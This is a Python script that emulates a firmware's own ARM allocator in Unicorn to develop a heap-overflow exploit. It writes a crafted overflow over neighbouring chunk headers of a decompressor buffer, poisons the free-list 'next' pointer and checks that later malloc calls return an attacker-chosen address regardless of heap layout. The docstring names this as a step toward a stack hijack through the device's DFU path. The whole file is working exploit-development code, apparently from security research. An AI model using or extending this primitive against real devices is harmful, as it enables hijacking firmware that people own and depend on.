#!/usr/bin/env python3
"""Exercise the real allocator with the neighbour-chunk overflow.

Why this exists: the stack hijack needs the absolute heap address (`0x17C`
window).  The chunks next to the decompressor's input buffer have a *fixed
offset* from that buffer, so a short overflow (`total = 0x2420`) corrupts
them without knowing where the heap is.  This script runs the firmware's own
`malloc`/`free` (`0xdf14c`/`0xdf258`) in Unicorn, shifts the heap by a dummy
allocation to imitate boot allocations, and reports:

  * the heap geometry before and after the three `free` calls;
  * whether the free list ends up as predicted (one merged chunk whose
    `next` we control);
  * what the next `malloc` returns, and whether that address is independent
    of the heap shift.

Band untouched; flash is the recovered payload, SRAM is emulated.
"""

from __future__ import annotations

import struct
import sys

from unicorn import UC_HOOK_CODE
from unicorn.arm_const import (
    UC_ARM_REG_LR,
    UC_ARM_REG_PC,
    UC_ARM_REG_R0,
    UC_ARM_REG_SP,
)

sys.path.insert(0, "../2026-11-29-offline-emulation")
from probe import Machine, SRAM_TOP  # noqa: E402

CTRL = 0x2000401C
TRAP = 0x0FF0_0000
MALLOC = 0xDF14C
FREE = 0xDF258

# Fixed offsets from the input buffer pointer.
OFF_OUT_HDR = 0x1400          # output chunk header
OFF_STATE_HDR = 0x2408        # state chunk header
OFF_FREE_HDR = 0x2418         # free remainder chunk header
TOTAL = OFF_FREE_HDR + 8      # enough to own the whole free chunk header

IN_USE = 0x8000_0000


class Alloc:
    def __init__(self, payload: bytes) -> None:
        m = Machine(payload)
        self.uc = uc = m.uc
        sp = SRAM_TOP - 0x20
        uc.reg_write(UC_ARM_REG_SP, sp)
        uc.mem_write(sp, bytes(0x20))
        self.calls = 0

        def skip(uc, address, _size, _user):
            # Logging, scheduler and mutex helpers: not part of the
            # allocator's data flow, return immediately.
            if address in (0xDE098, 0xDDF3C, 0xDDF50, 0x30BD4, 0x30C5C):
                uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))

        uc.hook_add(UC_HOOK_CODE, skip)

    def _call(self, fn: int, *args: int) -> int:
        uc = self.uc
        for i, a in enumerate(args):
            uc.reg_write(UC_ARM_REG_R0 + i, a)
        self.calls += 1
        ret = TRAP + self.calls * 4
        uc.reg_write(UC_ARM_REG_LR, ret | 1)
        # A tiny trampoline: bx lr to the trap, which is an infinite loop we
        # stop on.  Simpler: start and stop at the return address.
        uc.emu_start(fn | 1, ret, count=2_000_000)
        return uc.reg_read(UC_ARM_REG_R0)

    def malloc(self, n: int) -> int:
        return self._call(MALLOC, n)

    def free(self, p: int) -> None:
        self._call(FREE, p)

    def u32(self, a: int) -> int:
        return struct.unpack("<I", self.uc.mem_read(a, 4))[0]

    def dump(self, label: str) -> None:
        uc = self.uc
        head = self.u32(CTRL)
        print(f"  [{label}] ctrl head=0x{head:08x} "
              f"max=0x{self.u32(CTRL + 0x10):x}")
        n, p = 0, head
        while p and n < 6:
            nxt, size = self.u32(p), self.u32(p + 4)
            print(f"      chunk 0x{p:08x}: next=0x{nxt:08x} size=0x{size:x}")
            p = nxt
            n += 1


def run_redirect(payload: bytes, shift: int, sessions: bool = False) -> None:
    """Stage-1 poisoning, then the two 0x2000 allocations D2 performs.

    Output chunk is shortened to 0x10 and state to 0x8, so the merged chunk
    is 0x1418 < 0x2008 and both 0x2000 requests skip it.  The remainder is
    shortened to 0, so the walk reaches the literal `next` we write.

    With ``sessions`` the two 0x2000 session buffers of the previous DFU
    session are allocated before the decompressor and freed after it, which
    is what the real D6 abort does.
    """
    print(f"== redirect shift=0x{shift:x} sessions={sessions}")
    a = Alloc(payload)
    if shift:
        a.malloc(shift)
    sess = [a.malloc(0x2000), a.malloc(0x2000)] if sessions else []
    buf = a.malloc(0x1400)
    out = a.malloc(0x1000)
    state = a.malloc(4)
    print(f"  session={[hex(x) for x in sess]} buf=0x{buf:08x} "
          f"out=0x{out:08x} state=0x{state:08x}")

    spray = bytearray(TOTAL)
    struct.pack_into("<II", spray, OFF_OUT_HDR, 0, 0x10 | IN_USE)
    struct.pack_into("<II", spray, OFF_STATE_HDR, 0, 0x8 | IN_USE)
    # Fake chunk at ctrl+4: [A+4] is ctrl[2] = the sentinel address
    # (0x20033968), which is large enough for any 0x2000 request.
    struct.pack_into("<II", spray, OFF_FREE_HDR, 0x20004020, 0)
    a.uc.mem_write(buf, bytes(spray))

    a.free(buf)
    a.free(out)
    a.free(state)
    if sessions:
        for p in sess:
            a.free(p)
    a.dump("after frees")

    first = a.malloc(0x2000)
    print(f"  D2 malloc(0x2000) #1 -> 0x{first:08x}")
    second = a.malloc(0x2000)
    print(f"  D2 malloc(0x2000) #2 -> 0x{second:08x}")
    third = a.malloc(0x1400)
    print(f"  decompressor malloc(0x1400) -> 0x{third:08x}")
    return first, second, third


def run(payload: bytes, shift: int, fake_next: int, fake_size: int,
        request: int, node_size: int = 0) -> None:
    print(f"== shift=0x{shift:x} fake_next=0x{fake_next:08x} "
          f"fake_size=0x{fake_size:x} request=0x{request:x}")
    a = Alloc(payload)
    dummy = a.malloc(shift) if shift else 0
    buf = a.malloc(0x1400)
    out = a.malloc(0x1000)
    state = a.malloc(4)
    print(f"  dummy=0x{dummy:08x} buf=0x{buf:08x} out=0x{out:08x} "
          f"state=0x{state:08x}")
    a.dump("after allocs")

    spray = bytearray(TOTAL)
    # Output chunk header: free() accepts it only with next == 0 and the
    # in-use bit set.
    struct.pack_into("<II", spray, OFF_OUT_HDR, 0, 0x1008 | IN_USE)
    # State chunk header, same rule.
    struct.pack_into("<II", spray, OFF_STATE_HDR, 0, 0x10 | IN_USE)
    # Remainder chunk (free): next and size are ours.
    struct.pack_into("<II", spray, OFF_FREE_HDR, fake_next, fake_size)
    a.uc.mem_write(buf, bytes(spray))
    if node_size:
        a.uc.mem_write(fake_next, struct.pack("<II", 0, node_size))

    a.free(buf)
    a.dump("after free(input)")
    a.free(out)
    a.dump("after free(output)")
    a.free(state)
    a.dump("after free(state)")

    got = a.malloc(request)
    print(f"  malloc(0x{request:x}) -> 0x{got:08x}")
    if got:
        print(f"    user bytes at ret: {bytes(a.uc.mem_read(got, 8)).hex()}")
    a.free(got) if got else None
    return got


def main(argv: list[str]) -> int:
    payload = open(argv[1] if len(argv) > 1 else "/tmp/opencode/payload.bin",
                   "rb").read()
    shifts = [0x0, 0x1000, 0x8000, 0x18000]
    for shift in shifts:
        run(payload, shift, fake_next=0, fake_size=0, request=0x20)
    print()
    print("### literal redirect: terminator node at 0x2007fe7c with size 0x3008")
    for shift in shifts:
        run(payload, shift, fake_next=0x2007FE7C, fake_size=0,
            request=0x3000, node_size=0x3008)
    print()
    print("### redirect: shorten output/state so D2's malloc(0x2000) skips to")
    print("### the literal next pointer (ctrl+4)")
    results = [run_redirect(payload, shift) for shift in shifts]
    fixed = len(set(results)) == 1
    print(f"  all shifts fixed: {fixed}")
    for r in results:
        print("   ", [f"0x{x:08x}" for x in r])
    print()
    print("### same, but with the previous session's two 0x2000 buffers")
    print("### freed after the decompressor (real D6 abort order)")
    results = [run_redirect(payload, shift, sessions=True) for shift in shifts]
    fixed = len(set(results)) == 1
    print(f"  all shifts fixed: {fixed}")
    for r in results:
        print("   ", [f"0x{x:08x}" for x in r])
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
